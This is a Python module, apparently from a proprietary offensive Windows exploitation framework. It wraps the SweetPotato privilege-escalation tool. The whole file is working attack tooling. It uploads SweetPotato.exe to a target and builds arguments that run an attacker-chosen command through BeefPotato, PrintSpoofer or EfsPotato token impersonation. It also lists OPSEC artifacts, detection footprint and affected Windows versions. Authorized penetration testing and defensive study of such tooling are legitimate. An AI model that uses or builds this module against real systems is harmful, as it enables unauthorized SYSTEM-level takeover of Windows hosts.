"""
winxploit.modules.escalation.potato.sweet_potato - SweetPotato
================================================================

Implements the SweetPotato privilege escalation technique which combines
multiple sub-techniques (BeefPotato, PrintSpoofer, and EfsPotato) into
a single tool with automatic fallback logic.

**Mechanism**: SweetPotato attempts several token impersonation methods
in sequence until one succeeds:

1. **BeefPotato** -- DCOM/NTLM reflection (RottenPotato-style).
2. **PrintSpoofer** -- Named pipe impersonation via the Print Spooler.
3. **EfsPotato** -- EFS RPC interface abuse (MS-EFSR).

The combined approach provides broad OS coverage at the cost of a
slightly higher OPSEC footprint.

Affected OS: Windows 10 (1607+), Windows 11, Windows Server 2016-2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class SweetPotato(PotatoModuleBase):
    """SweetPotato combined privilege escalation (BeefPotato + PrintSpoofer
    + EfsPotato).

    This variant bundles multiple sub-techniques and attempts them in
    sequence, providing wide compatibility across modern Windows versions.
    The trade-off is a medium OPSEC rating due to multiple technique
    attempts that may generate additional telemetry.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/sweet_potato"
    description = (
        "SweetPotato -- combined BeefPotato + PrintSpoofer + EfsPotato "
        "with automatic fallback for broad OS support"
    )
    authors = ["@CCob", "Hackchive Labs"]
    references = [
        "https://github.com/CCob/SweetPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (SweetPotato executable)",
        "DCOM activation attempt (BeefPotato mode)",
        "Print Spooler named pipe (PrintSpoofer mode)",
        "EFS RPC call (EfsPotato mode)",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607+)",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "sweet_potato"
    variant_binary = "SweetPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="MODE",
            description="Exploitation mode: 1=BeefPotato, 2=PrintSpoofer, 3=EfsPotato, auto=try all",
            option_type=OptionType.ENUM,
            required=False,
            default="auto",
            choices=["auto", "1", "2", "3"],
        )
        self.register_option(
            name="PIPE_NAME",
            description="Custom named pipe name for PrintSpoofer mode",
            option_type=OptionType.STRING,
            required=False,
        )

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build SweetPotato command-line arguments."""
        command = self.get_option("COMMAND")
        clsid = self.get_option("CLSID")
        port = self.get_option("LISTENER_PORT")
        mode = self.get_option("MODE")
        pipe_name = self.get_option("PIPE_NAME")

        args = [
            f'-p "{command}"',
        ]

        if clsid:
            args.append(f"-c {clsid}")

        if port:
            args.append(f"-l {port}")

        if mode and mode != "auto":
            args.append(f"-m {mode}")

        if pipe_name:
            args.append(f'-n "{pipe_name}"')

        return " ".join(args)
